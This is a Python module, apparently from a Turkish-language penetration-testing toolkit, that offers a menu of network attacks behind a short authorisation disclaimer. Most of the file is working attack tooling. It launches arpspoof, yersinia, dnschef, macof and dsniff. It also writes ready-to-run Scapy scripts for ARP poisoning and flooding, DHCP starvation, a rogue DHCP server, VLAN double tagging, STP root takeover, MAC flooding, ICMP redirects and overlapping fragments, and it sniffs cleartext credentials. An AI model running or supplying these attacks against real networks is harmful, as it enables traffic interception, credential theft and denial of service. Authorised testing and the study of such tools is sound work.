import shutil
import os
import socket
import struct
import time
from core.ui import section, hdr, ok, err, info, warn, ask, C
from core.executor import run_tool
from core.logger import add_finding

DISCLAIMER = f"""
  {C.RED}{C.BOLD}╔══════════════════════════════════════════════════════════════╗
  ║  UYARI: Bu modüldeki araçlar yalnızca YETKİLİ sızma testi   ║
  ║  ortamlarında kullanılabilir. Yetkisiz kullanım yasaldışıdır.║
  ╚══════════════════════════════════════════════════════════════╝{C.RESET}
"""

def show_disclaimer():
    print(DISCLAIMER)
    ch = ask("Devam etmek istiyor musunuz? (e/H) ")
    return ch.lower() == "e"


# ─── ARP SALDIRI / ZEHİRLEME ─────────────────────────────────────
def arp_attack_menu():
    section("📡 ARP SALDIRI & ZEHİRLEME")
    hdr("ARP Protokol Saldırıları")
    opts = {
        "1": "ARP Spoofing (arpspoof — klasik)",
        "2": "ARP Spoofing (scapy — Python tabanlı)",
        "3": "Ağdaki cihazları ARP ile tara (arp-scan / scapy)",
        "4": "ARP Cache Poisoning — Gratuitous ARP gönder (scapy)",
        "5": "ARP Flood (ağı kilitlemek için)",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0": return

    if ch == "1":
        hdr("ARP Spoofing (arpspoof)")
        iface = ask("Arayüz (eth0): ") or "eth0"
        gateway = ask("Gateway IP: ")
        victim = ask("Kurban IP: ")
        info(f"Terminal 1: arpspoof -i {iface} -t {victim} {gateway}")
        info(f"Terminal 2: arpspoof -i {iface} -t {gateway} {victim}")
        info("IP Forwarding: echo 1 > /proc/sys/net/ipv4/ip_forward")
        if shutil.which("arpspoof"):
            ch2 = ask("Başlat? (e/H) ")
            if ch2.lower() == "e":
                run_tool(["arpspoof", "-i", iface, "-t", victim, gateway], timeout=0)

    elif ch == "2":
        hdr("ARP Spoofing (Scapy / Python)")
        victim = ask("Kurban IP: ")
        gateway = ask("Gateway IP: ")
        iface = ask("Arayüz: ") or "eth0"
        # Scapy tabanlı ARP zehirleme scripti üret
        script = f"""#!/usr/bin/env python3
from scapy.all import ARP, Ether, sendp, get_if_hwaddr
import time, sys

victim_ip   = "{victim}"
gateway_ip  = "{gateway}"
iface       = "{iface}"
my_mac      = get_if_hwaddr(iface)

def poison(target_ip, spoof_ip):
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2, pdst=target_ip, psrc=spoof_ip, hwsrc=my_mac
    )
    sendp(pkt, iface=iface, verbose=False)

print("[*] ARP Poisoning başlatıldı. Ctrl+C ile durdur.")
try:
    while True:
        poison(victim_ip, gateway_ip)
        poison(gateway_ip, victim_ip)
        time.sleep(2)
except KeyboardInterrupt:
    print("\\n[!] Durduruldu.")
"""
        fname = "arp_poison.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")
        info(f"Çalıştır: python3 {fname}")

    elif ch == "3":
        hdr("ARP ile Ağ Tarama")
        subnet = ask("Subnet (örn: 192.168.1.0/24): ")
        if shutil.which("arp-scan"):
            run_tool(["arp-scan", "--interface=eth0", subnet], timeout=60)
        elif shutil.which("nmap"):
            run_tool(["nmap", "-sn", "-PR", subnet], timeout=120)
        else:
            info(f"arp-scan -I eth0 {subnet}")
            warn("arp-scan bulunamadı. sudo apt install arp-scan")

    elif ch == "4":
        hdr("Gratuitous ARP (Scapy)")
        fake_ip = ask("Sahte IP (örn: gateway IP): ")
        iface = ask("Arayüz: ") or "eth0"
        script = f"""from scapy.all import *
pkt = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(op=2, psrc="{fake_ip}", pdst="{fake_ip}")
sendp(pkt, iface="{iface}", count=100, inter=0.1, verbose=True)
print("Gratuitous ARP gönderildi.")
"""
        fname = "gratuitous_arp.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")

    elif ch == "5":
        hdr("ARP Flood (Scapy)")
        iface = ask("Arayüz: ") or "eth0"
        count = ask("Paket sayısı [5000]: ") or "5000"
        script = f"""from scapy.all import *
import random
def random_mac():
    return ":".join(["%02x"%random.randint(0,255) for _ in range(6)])
def random_ip():
    return ".".join([str(random.randint(1,254)) for _ in range(4)])

pkts = [Ether(src=random_mac(), dst="ff:ff:ff:ff:ff:ff")/ARP(
    op=1, hwsrc=random_mac(), psrc=random_ip(), pdst=random_ip())
    for _ in range({count})]
sendp(pkts, iface="{iface}", verbose=True)
print("ARP Flood tamamlandı.")
"""
        fname = "arp_flood.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")
        info(f"Çalıştır: python3 {fname}")


# ─── DHCP SALDIRI ─────────────────────────────────────────────────
def dhcp_attack_menu():
    section("🏠 DHCP SALDIRI MODÜLü")
    opts = {
        "1": "DHCP Starvation (Scapy — tüm IP havuzunu tüket)",
        "2": "DHCP Spoofing / Rogue DHCP Server",
        "3": "DHCP Starvation (yersinia)",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0": return

    if ch == "1":
        hdr("DHCP Starvation (Scapy)")
        iface = ask("Arayüz: ") or "eth0"
        count = ask("İstek sayısı [1000]: ") or "1000"
        script = f"""from scapy.all import *
import random, time

iface = "{iface}"
print("[*] DHCP Starvation başlatıldı...")

for i in range({count}):
    mac = ":".join(["%02x" % random.randint(0, 255) for _ in range(6)])
    chaddr = bytes(int(x, 16) for x in mac.split(":")) + b"\\x00" * 10

    pkt = (
        Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
        IP(src="0.0.0.0", dst="255.255.255.255") /
        UDP(sport=68, dport=67) /
        BOOTP(chaddr=chaddr, xid=random.randint(1, 2**32-1)) /
        DHCP(options=[("message-type", "discover"), "end"])
    )
    sendp(pkt, iface=iface, verbose=False)
    if i % 100 == 0:
        print(f"  [{{i}}/{count}] gönderildi...")

print("[+] DHCP Starvation tamamlandı!")
"""
        fname = "dhcp_starvation.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")
        info(f"Çalıştır: sudo python3 {fname}")

    elif ch == "2":
        hdr("Rogue DHCP Server")
        iface = ask("Arayüz: ") or "eth0"
        fake_gw = ask("Sahte Gateway IP (kendi IP): ")
        dns = ask("Sahte DNS IP (kendi IP): ")
        lease_start = ask("Lease IP başlangıcı [192.168.1.100]: ") or "192.168.1.100"
        script = f"""from scapy.all import *

iface       = "{iface}"
server_ip   = "{fake_gw}"
fake_gw     = "{fake_gw}"
fake_dns    = "{dns}"
lease_pool  = iter([f"192.168.1.{{i}}" for i in range(100, 200)])

def handle(pkt):
    if DHCP in pkt:
        msg_type = next((v for k,v in pkt[DHCP].options if k == "message-type"), None)
        if msg_type == 1:  # DISCOVER
            offered_ip = next(lease_pool, "192.168.1.200")
            reply = (
                Ether(dst=pkt[Ether].src) /
                IP(src=server_ip, dst="255.255.255.255") /
                UDP(sport=67, dport=68) /
                BOOTP(op=2, yiaddr=offered_ip, siaddr=server_ip, chaddr=pkt[BOOTP].chaddr, xid=pkt[BOOTP].xid) /
                DHCP(options=[
                    ("message-type","offer"),
                    ("server_id", server_ip),
                    ("lease_time", 86400),
                    ("router", fake_gw),
                    ("name_server", fake_dns),
                    ("subnet_mask","255.255.255.0"),
                    "end"
                ])
            )
            sendp(reply, iface=iface, verbose=False)
            print(f"[+] DHCP Offer gönderildi: {{offered_ip}} -> {{pkt[Ether].src}}")

print("[*] Rogue DHCP sunucu dinleniyor...")
sniff(iface=iface, filter="udp and port 67", prn=handle, store=False)
"""
        fname = "rogue_dhcp.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")
        info(f"Çalıştır: sudo python3 {fname}")

    elif ch == "3":
        hdr("Yersinia DHCP Starvation")
        iface = ask("Arayüz: ") or "eth0"
        if shutil.which("yersinia"):
            run_tool(["yersinia", "dhcp", "-attack", "1", "-interface", iface], timeout=60)
        else:
            info(f"Komut: yersinia dhcp -attack 1 -interface {iface}")
            warn("yersinia bulunamadı. sudo apt install yersinia")


# ─── DNS SALDIRI ──────────────────────────────────────────────────
def dns_attack_menu():
    section("🌐 DNS SALDIRI MODÜLü")
    opts = {
        "1": "DNS Amplification (test/bilgi)",
        "2": "DNS Cache Poisoning (dnschef)",
        "3": "DNS Brute Force (dnsrecon / fierce)",
        "4": "DNS Zone Transfer (dig AXFR)",
        "5": "Subdomain Enum (amass / subfinder)",
        "6": "DNS over HTTPS Tespiti",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0": return

    if ch == "1":
        hdr("DNS Amplification Saldırısı — Bilgi")
        print(f"""
  {C.CYAN}DNS Amplification Nasıl Çalışır?{C.RESET}
  Saldırgan, kurbanın IP'si ile sahte ANY sorgusu gönderir.
  DNS sunucu büyük yanıtı kurbanın IP'sine iletir (300x amplifikasyon).

  {C.YELLOW}Test komutu (kendi sisteminde):{C.RESET}
  dig @<DNS_SUNUCU> ANY isc.org +notcp   (yanıt boyutunu ölç)

  {C.GREEN}Mitigasyon:{C.RESET}
  - Response Rate Limiting (RRL)
  - Recursion kısıtlaması
  - ANY sorgu tipi engelleme
        """)

    elif ch == "2":
        hdr("DNS Spoof (dnschef)")
        domain = ask("Hedef domain: ")
        fake_ip = ask("Yönlendirilecek IP (kendi IP): ")
        if shutil.which("dnschef"):
            run_tool(["dnschef", f"--fakeip={fake_ip}", f"--fakedomains={domain}",
                      "--interface=0.0.0.0"], timeout=0)
        else:
            info(f"dnschef --fakeip={fake_ip} --fakedomains={domain} --interface=0.0.0.0")
            warn("dnschef bulunamadı. pip install dnschef")

    elif ch == "3":
        hdr("DNS Brute Force (dnsrecon)")
        domain = ask("Hedef domain: ")
        if shutil.which("dnsrecon"):
            run_tool(["dnsrecon", "-d", domain, "-t", "brt"], timeout=300)
        elif shutil.which("fierce"):
            run_tool(["fierce", "--domain", domain], timeout=300)
        else:
            info(f"dnsrecon -d {domain} -t brt")
            info(f"fierce --domain {domain}")
            warn("dnsrecon veya fierce bulunamadı.")

    elif ch == "4":
        hdr("DNS Zone Transfer (AXFR)")
        domain = ask("Hedef domain: ")
        ns = ask("NS Sunucu IP (boş=otomatik): ")
        if not ns:
            # NS otomatik bul
            import subprocess
            try:
                result = subprocess.run(["dig", "+short", "NS", domain],
                                         capture_output=True, text=True, timeout=10)
                ns_list = result.stdout.strip().splitlines()
                if ns_list:
                    ns = ns_list[0].rstrip(".")
                    info(f"NS sunucu: {ns}")
            except:
                ns = domain
        if shutil.which("dig"):
            run_tool(["dig", f"@{ns}", domain, "AXFR"], timeout=30)
        else:
            info(f"dig @{ns} {domain} AXFR")
            warn("dig bulunamadı.")

    elif ch == "5":
        hdr("Subdomain Enumeration")
        domain = ask("Hedef domain: ")
        if shutil.which("amass"):
            run_tool(["amass", "enum", "-passive", "-d", domain], timeout=300)
        elif shutil.which("subfinder"):
            run_tool(["subfinder", "-d", domain, "-silent"], timeout=300)
        elif shutil.which("dnsrecon"):
            run_tool(["dnsrecon", "-d", domain, "-t", "std"], timeout=300)
        else:
            warn("amass, subfinder veya dnsrecon bulunamadı.")
            info("go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest")

    elif ch == "6":
        hdr("DNS over HTTPS (DoH) Tespiti")
        target = ask("Hedef domain: ")
        import urllib.request
        try:
            url = f"https://cloudflare-dns.com/dns-query?name={target}&type=A"
            req = urllib.request.Request(url, headers={"accept": "application/dns-json"})
            with urllib.request.urlopen(req, timeout=5) as r:
                import json
                data = json.loads(r.read())
                for ans in data.get("Answer", []):
                    ok(f"{ans.get('name')} → {ans.get('data')} (TTL: {ans.get('TTL')})")
        except Exception as e:
            err(f"DoH sorgu hatası: {e}")


# ─── PORT SCAN & ENUMERATION GELİŞMİŞ ────────────────────────────
def advanced_scan_menu():
    section("🔍 GELİŞMİŞ PORT TARAMA & ENUMERATION")
    opts = {
        "1":  "Nmap — Firewall Bypass (Fragmented / Decoy)",
        "2":  "Nmap — Idle/Zombie Scan (gizli tarama)",
        "3":  "Nmap — IP Protocol Scan",
        "4":  "Masscan — Ultra hızlı port tarama",
        "5":  "RustScan — Modern hızlı tarama",
        "6":  "Nmap — Servis Banner Grabbing",
        "7":  "Netcat — Manuel Banner Grabbing",
        "8":  "SNMP Enumeration (snmpwalk)",
        "9":  "LDAP Enumeration",
        "10": "Redis Enumeration",
        "11": "FTP Anonim Giriş Testi",
        "12": "Telnet Banner Grabbing",
        "0":  "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k:>2}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0": return

    target = ask("Hedef IP/Host: ")
    if not target: return

    if ch == "1":
        hdr("Nmap Firewall Bypass")
        decoy = ask("Decoy IP listesi (örn: 1.1.1.1,2.2.2.2 boş=yok): ")
        mtu = ask("MTU Fragmentasyon [8]: ") or "8"
        cmd = ["nmap", "-sS", f"-f", "--mtu", mtu, "-T2", target]
        if decoy:
            cmd += ["-D", decoy]
        run_tool(cmd, timeout=300)

    elif ch == "2":
        hdr("Idle/Zombie Scan")
        zombie = ask("Zombie IP (idle olan makine): ")
        port = ask("Hedef port [80]: ") or "80"
        if shutil.which("nmap"):
            run_tool(["nmap", "-sI", f"{zombie}:{port}", "-p", "1-1000", target], timeout=300)

    elif ch == "3":
        hdr("IP Protocol Scan (Nmap -sO)")
        run_tool(["nmap", "-sO", target], timeout=120)

    elif ch == "4":
        hdr("Masscan")
        ports = ask("Port aralığı [0-65535]: ") or "0-65535"
        rate = ask("Rate (pps) [10000]: ") or "10000"
        if shutil.which("masscan"):
            run_tool(["masscan", target, f"-p{ports}", f"--rate={rate}",
                      "--open-only"], timeout=300)
        else:
            info(f"masscan {target} -p{ports} --rate={rate} --open-only")
            warn("masscan bulunamadı. sudo apt install masscan")

    elif ch == "5":
        hdr("RustScan")
        if shutil.which("rustscan"):
            run_tool(["rustscan", "-a", target, "--", "-sV", "-sC"], timeout=300)
        else:
            info(f"rustscan -a {target} -- -sV -sC")
            warn("rustscan bulunamadı. cargo install rustscan")

    elif ch == "6":
        hdr("Banner Grabbing (Nmap)")
        ports = ask("Portlar [21,22,80,443,3306,8080]: ") or "21,22,80,443,3306,8080"
        run_tool(["nmap", "-sV", "--version-intensity", "9",
                  "-p", ports, target], timeout=180)

    elif ch == "7":
        hdr("Netcat Banner Grabbing")
        port = ask("Port: ")
        if shutil.which("nc"):
            info(f"nc -nv {target} {port}")
            run_tool(["nc", "-nv", "-w", "3", target, port], timeout=10)

    elif ch == "8":
        hdr("SNMP Enumeration")
        community = ask("Community string [public]: ") or "public"
        if shutil.which("snmpwalk"):
            run_tool(["snmpwalk", "-v2c", "-c", community, target], timeout=60)
        else:
            info(f"snmpwalk -v2c -c {community} {target}")
            warn("snmpwalk bulunamadı. sudo apt install snmp")

    elif ch == "9":
        hdr("LDAP Enumeration")
        if shutil.which("ldapsearch"):
            run_tool(["ldapsearch", "-x", "-H", f"ldap://{target}",
                      "-b", "", "-s", "base"], timeout=30)
        else:
            info(f"ldapsearch -x -H ldap://{target} -b '' -s base")

    elif ch == "10":
        hdr("Redis Enumeration")
        port = ask("Port [6379]: ") or "6379"
        if shutil.which("redis-cli"):
            run_tool(["redis-cli", "-h", target, "-p", port, "info"], timeout=15)
        else:
            info(f"redis-cli -h {target} -p {port} info")
            info(f"nc -nv {target} {port}  (sonra: INFO komutunu gir)")

    elif ch == "11":
        hdr("FTP Anonim Giriş Testi")
        import ftplib
        try:
            ftp = ftplib.FTP(target, timeout=5)
            ftp.login("anonymous", "anonymous@")
            ok(f"Anonim FTP girişi BAŞARILI: {target}")
            files = []
            ftp.retrlines("LIST", files.append)
            for f in files[:20]:
                print(f"  {C.DIM}{f}{C.RESET}")
            ftp.quit()
            add_finding(f"Anonim FTP erişimi: {target}")
        except Exception as e:
            err(f"FTP bağlantı hatası: {e}")

    elif ch == "12":
        hdr("Telnet Banner")
        port = ask("Port [23]: ") or "23"
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, int(port)))
            banner = s.recv(1024).decode(errors="replace")
            ok(f"Banner: {banner[:300]}")
            s.close()
        except Exception as e:
            err(f"Telnet hatası: {e}")


# ─── VLAN & L2 SALDIRI ────────────────────────────────────────────
def l2_attack_menu():
    section("🔀 L2 / VLAN SALDIRI MODÜLü")
    opts = {
        "1": "VLAN Hopping (Switch Spoofing — yersinia)",
        "2": "VLAN Hopping (Double Tagging — bilgi & araç)",
        "3": "STP (Spanning Tree) Saldırısı — Root Bridge Ele Geçirme",
        "4": "CDP/LLDP Flooding",
        "5": "MAC Flooding (ağ anahtarını hub'a çevir)",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0": return

    if ch == "1":
        hdr("VLAN Hopping — Switch Spoofing (yersinia)")
        iface = ask("Arayüz: ") or "eth0"
        if shutil.which("yersinia"):
            run_tool(["yersinia", "dtp", "-attack", "1", "-interface", iface], timeout=30)
        else:
            info("yersinia dtp -attack 1 -interface eth0")
            warn("yersinia bulunamadı. sudo apt install yersinia")

    elif ch == "2":
        hdr("Double Tagging VLAN Hopping")
        native_vlan = ask("Native VLAN ID (örn: 1): ") or "1"
        target_vlan = ask("Hedef VLAN ID (örn: 100): ") or "100"
        iface = ask("Arayüz: ") or "eth0"
        info("Double Tagging için Scapy scripti üretiliyor...")
        script = f"""from scapy.all import *

iface = "{iface}"
native_vlan = {native_vlan}
target_vlan = {target_vlan}

# İç içe 802.1Q etiketi (Double Tag)
pkt = (
    Ether(dst="ff:ff:ff:ff:ff:ff") /
    Dot1Q(vlan=native_vlan) /      # Dış etiket (native VLAN)
    Dot1Q(vlan=target_vlan) /      # İç etiket (hedef VLAN)
    IP(dst="255.255.255.255") /
    ICMP()
)

sendp(pkt, iface=iface, count=10, verbose=True)
print(f"[+] Double Tagged paket gönderildi -> VLAN {target_vlan}")
"""
        fname = "double_tag_vlan.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")
        info(f"Çalıştır: sudo python3 {fname}")

    elif ch == "3":
        hdr("STP Root Bridge Ele Geçirme")
        iface = ask("Arayüz: ") or "eth0"
        if shutil.which("yersinia"):
            run_tool(["yersinia", "stp", "-attack", "4", "-interface", iface], timeout=30)
        else:
            info("yersinia stp -attack 4 -interface eth0  (Root Bridge Claim)")
            warn("yersinia bulunamadı.")
            info("Scapy alternatifi:")
            script = f"""from scapy.all import *
# Root Bridge Claim — öncelik 0 (en düşük = en yüksek öncelik)
pkt = Ether(dst="01:80:c2:00:00:00") / LLC() / STP(
    proto=0, version=0, bpdutype=0, bpduflags=0,
    rootid=0, rootmac="aa:bb:cc:dd:ee:ff",
    pathcost=0, bridgeid=0, bridgemac="aa:bb:cc:dd:ee:ff",
    portid=0x8001, age=0, maxage=20, hellotime=2, fwddelay=15
)
sendp(pkt, iface="{iface}", count=50, inter=0.1, verbose=True)
"""
            fname = "stp_attack.py"
            with open(fname, "w") as f:
                f.write(script)
            ok(f"Script oluşturuldu: {fname}")

    elif ch == "4":
        hdr("CDP Flooding (Yersinia)")
        iface = ask("Arayüz: ") or "eth0"
        if shutil.which("yersinia"):
            run_tool(["yersinia", "cdp", "-attack", "1", "-interface", iface], timeout=30)
        else:
            info("yersinia cdp -attack 1 -interface eth0")

    elif ch == "5":
        hdr("MAC Flooding — CAM Table Overflow")
        iface = ask("Arayüz: ") or "eth0"
        count = ask("Paket sayısı [10000]: ") or "10000"
        if shutil.which("macof"):
            run_tool(["macof", "-i", iface, "-n", count], timeout=60)
        else:
            script = f"""from scapy.all import *
import random

iface = "{iface}"
count = {count}

def rand_mac():
    return ":".join("%02x" % random.randint(0,255) for _ in range(6))

print(f"[*] MAC Flooding başlatıldı ({count} paket)...")
pkts = [Ether(src=rand_mac(), dst=rand_mac())/IP(src=f"10.{{random.randint(0,255)}}.{{random.randint(0,255)}}.{{random.randint(1,254)}}", dst="255.255.255.255")/ICMP()
        for _ in range(count)]
sendp(pkts, iface=iface, verbose=False)
print("[+] MAC Flooding tamamlandı.")
"""
            fname = "mac_flood.py"
            with open(fname, "w") as f:
                f.write(script)
            ok(f"Script oluşturuldu: {fname}")
            info(f"Çalıştır: sudo python3 {fname}")


# ─── ICMP & IP SALDIRI ────────────────────────────────────────────
def icmp_attack_menu():
    section("📶 ICMP / IP SALDIRI MODÜLü")
    opts = {
        "1": "Ping Sweep (Nmap -sn)",
        "2": "ICMP Redirect Saldırısı (Scapy)",
        "3": "Smurf Saldırısı — Broadcast ICMP Flood (bilgi)",
        "4": "IP Fragmentation / Overlapping Fragments (Teardrop benzeri)",
        "5": "Traceroute (port bazlı — Nmap)",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0": return

    target = ask("Hedef IP/Subnet: ")
    if not target: return

    if ch == "1":
        hdr("Ping Sweep")
        run_tool(["nmap", "-sn", target, "--open"], timeout=120)

    elif ch == "2":
        hdr("ICMP Redirect Saldırısı (Scapy)")
        iface = ask("Arayüz: ") or "eth0"
        victim = ask("Kurban IP: ")
        fake_gw = ask("Sahte Gateway IP: ")
        real_dst = ask("Gerçek hedef IP: ")
        script = f"""from scapy.all import *
pkt = (
    IP(src="{fake_gw}", dst="{victim}") /
    ICMP(type=5, code=1, gw="{fake_gw}") /
    IP(src="{victim}", dst="{real_dst}") /
    ICMP()
)
send(pkt, count=10, verbose=True)
print("[+] ICMP Redirect gönderildi.")
"""
        fname = "icmp_redirect.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")

    elif ch == "3":
        hdr("Smurf Saldırısı — Bilgi")
        print(f"""
  {C.CYAN}Smurf Saldırısı:{C.RESET}
  Kurban IP'si kaynaklıymış gibi broadcast adresine ICMP Echo gönderilir.
  Tüm ağ cihazları kurbanın IP'sine yanıt gönderir → amplifikasyon.

  {C.YELLOW}Mitigasyon:{C.RESET}
  - Yönlendiricilerde 'ip directed-broadcast' devre dışı bırakın
  - Broadcast ping yanıtlarını filtreleyin
        """)

    elif ch == "4":
        hdr("IP Fragmentation (Teardrop)")
        iface = ask("Arayüz: ") or "eth0"
        script = f"""from scapy.all import *
# Overlapping fragments
f1 = IP(dst="{target}", id=12345, flags="MF", frag=0)/ICMP()/("A"*32)
f2 = IP(dst="{target}", id=12345, flags=0, frag=3)/("B"*32)
send([f1, f2], iface="{iface}", count=100, inter=0.01, verbose=True)
print("[+] Overlapping fragment gönderildi.")
"""
        fname = "fragmentation.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")

    elif ch == "5":
        hdr("Traceroute (Nmap)")
        port = ask("Port [80]: ") or "80"
        run_tool(["nmap", "--traceroute", "-p", port, target], timeout=60)


# ─── PAKET ANALİZİ & SNIFFING ────────────────────────────────────
def sniffing_menu():
    section("📦 PAKET YAKALAMA & ANALİZ")
    opts = {
        "1": "tcpdump — Canlı paket yakalama",
        "2": "tcpdump — HTTP trafiği filtrele",
        "3": "tcpdump — DNS trafiği yakala",
        "4": "tcpdump — Giriş bilgileri ara (cleartext)",
        "5": "Wireshark başlat (GUI)",
        "6": "Scapy — Özel filtre ile paket yakalama",
        "7": "Credential Sniffing (dsniff)",
        "0": "Geri"
    }
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    ch = ask("Seçim: ")
    if ch == "0": return

    iface = ask("Arayüz (eth0): ") or "eth0"

    if ch == "1":
        count = ask("Paket sayısı [100]: ") or "100"
        out = ask("PCAP dosyası (boş=kaydetme): ")
        cmd = ["tcpdump", "-i", iface, "-c", count, "-nn"]
        if out: cmd += ["-w", out]
        if shutil.which("tcpdump"):
            run_tool(cmd, timeout=120)
        else:
            info(f"tcpdump -i {iface} -c {count} -nn")

    elif ch == "2":
        hdr("HTTP Trafik İzleme")
        if shutil.which("tcpdump"):
            run_tool(["tcpdump", "-i", iface, "-nn", "-A",
                      "port 80 or port 8080"], timeout=120)

    elif ch == "3":
        hdr("DNS Trafik İzleme")
        if shutil.which("tcpdump"):
            run_tool(["tcpdump", "-i", iface, "-nn", "port 53"], timeout=60)

    elif ch == "4":
        hdr("Cleartext Credential Arama")
        keywords = "password|passwd|pass|user|login|auth|credential"
        info(f"Regex: {keywords}")
        if shutil.which("tcpdump"):
            run_tool(["tcpdump", "-i", iface, "-nn", "-A", "-l",
                      "port 21 or port 23 or port 110 or port 143 or port 80"],
                     timeout=120)

    elif ch == "5":
        if shutil.which("wireshark"):
            run_tool(["wireshark", "-i", iface], timeout=0)
        else:
            warn("Wireshark bulunamadı. sudo apt install wireshark")

    elif ch == "6":
        hdr("Scapy Sniff")
        filt = ask("BPF filtre (örn: 'tcp port 80'): ") or "ip"
        count = ask("Paket sayısı [50]: ") or "50"
        script = f"""from scapy.all import *
pkts = sniff(iface="{iface}", filter="{filt}", count={count})
pkts.summary()
print(f"[+] {{len(pkts)}} paket yakalandı.")
"""
        fname = "scapy_sniff.py"
        with open(fname, "w") as f:
            f.write(script)
        ok(f"Script oluşturuldu: {fname}")
        info(f"Çalıştır: sudo python3 {fname}")

    elif ch == "7":
        hdr("dsniff — Cleartext Credential Sniff")
        if shutil.which("dsniff"):
            run_tool(["dsniff", "-i", iface], timeout=0)
        else:
            warn("dsniff bulunamadı. sudo apt install dsniff")


# ─── ANA MENÜ ─────────────────────────────────────────────────────
def run_network_attacks_module():
    if not show_disclaimer():
        return
    while True:
        section("⚔️ AĞ SALDIRI MODÜLLERİ")
        opts = {
            "1": "📡 ARP Saldırıları (Spoofing / Flood / Gratuitous)",
            "2": "🏠 DHCP Saldırıları (Starvation / Rogue Server)",
            "3": "🌐 DNS Saldırıları (Spoof / BruteForce / Zone Transfer)",
            "4": "🔍 Gelişmiş Port Tarama & Servis Enumeration",
            "5": "🔀 L2 / VLAN Saldırıları (MAC Flood / STP / VLAN Hopping)",
            "6": "📶 ICMP & IP Saldırıları (Redirect / Fragment / Sweep)",
            "7": "📦 Paket Yakalama & Sniffing (tcpdump / Scapy / dsniff)",
            "0": "Ana Menüye Dön"
        }
        for k, v in opts.items():
            color = C.RED if k != "0" else C.DIM
            print(f"  {color}[{k}]{C.RESET} {v}")

        ch = ask("Seçim: ")
        if ch == "0":
            break
        elif ch == "1":
            arp_attack_menu()
        elif ch == "2":
            dhcp_attack_menu()
        elif ch == "3":
            dns_attack_menu()
        elif ch == "4":
            advanced_scan_menu()
        elif ch == "5":
            l2_attack_menu()
        elif ch == "6":
            icmp_attack_menu()
        elif ch == "7":
            sniffing_menu()
